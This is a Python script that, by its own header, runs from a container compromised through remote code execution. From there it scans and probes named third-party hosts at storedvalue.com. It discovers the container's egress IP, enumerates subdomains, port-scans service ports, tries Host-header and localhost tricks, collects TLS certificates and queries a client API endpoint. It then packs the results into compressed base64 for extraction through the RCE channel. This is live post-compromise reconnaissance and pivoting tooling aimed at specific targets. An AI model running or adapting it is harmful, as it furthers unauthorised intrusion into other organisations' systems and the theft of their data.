#!/usr/bin/env python3
# i31573 c_net1: container-side network/business reachability probe of portal.storedvalue.com (65.82.130.73)
# and 173.61.78.92 (wbiprod DAO-SourceIP) from thumbor.wb RCE container AWS egress.
import socket, ssl, time, zlib, base64, sys

OUT = []
def P(*a):
    OUT.append(' '.join(str(x) for x in a))

def dns(host):
    try:
        return sorted(set(x[4][0] for x in socket.getaddrinfo(host, None, proto=socket.IPPROTO_TCP)))
    except Exception as e:
        return 'ERR %s %s' % (type(e).__name__, str(e)[:60])

def tcp(ip, port, t=2.5):
    s = socket.socket(); s.settimeout(t)
    st = time.time()
    try:
        s.connect((ip, port)); dt = time.time() - st; s.close(); return 'OPEN %.2fs' % dt
    except Exception as e:
        return 'FAIL %s %s' % (type(e).__name__, str(e)[:50])

def raw(ip, port, host, path='/', tls=False, sni=None, timeout=6, extra='', method='GET', body=None):
    try:
        s = socket.create_connection((ip, port), timeout=timeout)
        if tls:
            ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
            s = ctx.wrap_socket(s, server_hostname=sni or host)
        req = (method + ' ' + path + ' HTTP/1.1\r\nHost: ' + host + '\r\n'
               'User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/120 Safari/537.36\r\n'
               'Accept: */*\r\nConnection: close\r\n' + extra)
        if body is not None:
            req += 'Content-Length: %d\r\nContent-Type: application/x-www-form-urlencoded\r\n' % len(body)
        req += '\r\n' + (body or '')
        s.sendall(req.encode())
        s.settimeout(timeout)
        data = b''
        while len(data) < 30000:
            try: d = s.recv(8192)
            except socket.timeout: break
            if not d: break
            data += d
        s.close()
        head = data.split(b'\r\n\r\n', 1)[0].decode('latin1', 'replace')
        b = data.split(b'\r\n\r\n', 1)[1] if b'\r\n\r\n' in data else b''
        return 'st=%s len=%d | %s | body=%r' % (head.split('\r\n')[0] if head else '', len(data),
                                               head.replace('\r\n', ' || ')[:260], b[:200])
    except Exception as e:
        return 'ERR %s: %s' % (type(e).__name__, str(e)[:90])

def tls_hand(ip, port, sni, timeout=6):
    try:
        s = socket.create_connection((ip, port), timeout=timeout)
        ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
        ss = ctx.wrap_socket(s, server_hostname=sni)
        cert = ss.getpeercert()
        v = ss.version(); c = ss.cipher()
        ss.close()
        return 'TLS_OK %s %s subj=%s iss=%s san=%s' % (v, c, cert.get('subject'), cert.get('issuer'), cert.get('subjectAltName'))
    except Exception as e:
        return 'TLS_ERR %s: %s' % (type(e).__name__, str(e)[:110])

P('HOST', socket.gethostname())
try:
    import urllib.request
    for u in ['http://checkip.amazonaws.com', 'http://api.ipify.org']:
        try:
            P('EGRESS', u, urllib.request.urlopen(u, timeout=8).read().decode().strip())
        except Exception as e:
            P('EGRESS', u, 'ERR', type(e).__name__, str(e)[:60])
except Exception as e:
    P('EGRESS import err', e)

for h in ['portal.storedvalue.com', 'wbiprod.storedvalue.com', 'sftp.storedvalue.com', 'svc.storedvalue.com']:
    P('DNS', h, dns(h))

PORTS = [80, 443, 8080, 8443, 8000, 8001, 8158, 21, 22, 990, 25, 110, 143]
P('== TCP 65.82.130.73 (portal) ==')
for p in PORTS:
    P(' tcp', p, tcp('65.82.130.73', p))
P('== TCP 173.61.78.92 (wbiprod DAO-SourceIP) ==')
for p in PORTS:
    P(' tcp', p, tcp('173.61.78.92', p))
P('== TCP 65.82.130.107 (wbiprod, control) ==')
for p in [80, 443]:
    P(' tcp', p, tcp('65.82.130.107', p))

P('== HTTP/plain portal:80 ==')
P(' root Host=portal', raw('65.82.130.73', 80, 'portal.storedvalue.com', '/'))
P(' root Host=localhost', raw('65.82.130.73', 80, 'localhost', '/'))
P(' https? no')
P('== HTTP/plain 173.61.78.92:80 ==')
P(' root Host=wbiprod', raw('173.61.78.92', 80, 'wbiprod.storedvalue.com', '/'))
P(' wbir clientInfo Host=wbiprod', raw('173.61.78.92', 80, 'wbiprod.storedvalue.com', '/wbir/api/clientInfo/currys'))
P(' root Host=173.61.78.92', raw('173.61.78.92', 80, '173.61.78.92', '/'))

P('== TLS portal:443 ==')
P(' tls sni portal', tls_hand('65.82.130.73', 443, 'portal.storedvalue.com'))
P(' tls sni wbiprod', tls_hand('65.82.130.73', 443, 'wbiprod.storedvalue.com'))
P(' https root', raw('65.82.130.73', 443, 'portal.storedvalue.com', '/', tls=True, sni='portal.storedvalue.com'))
P('== TLS 173.61.78.92:443 ==')
P(' tls sni wbiprod', tls_hand('173.61.78.92', 443, 'wbiprod.storedvalue.com'))
P(' tls sni portal', tls_hand('173.61.78.92', 443, 'portal.storedvalue.com'))
P(' https wbir clientInfo', raw('173.61.78.92', 443, 'wbiprod.storedvalue.com', '/wbir/api/clientInfo/currys', tls=True, sni='wbiprod.storedvalue.com'))

txt = '\n'.join(OUT)
P('LEN', len(txt))
print(txt[:200])
print('ZB64 ' + base64.b64encode(zlib.compress(txt.encode('utf8', 'replace'), 9)).decode(), flush=True)
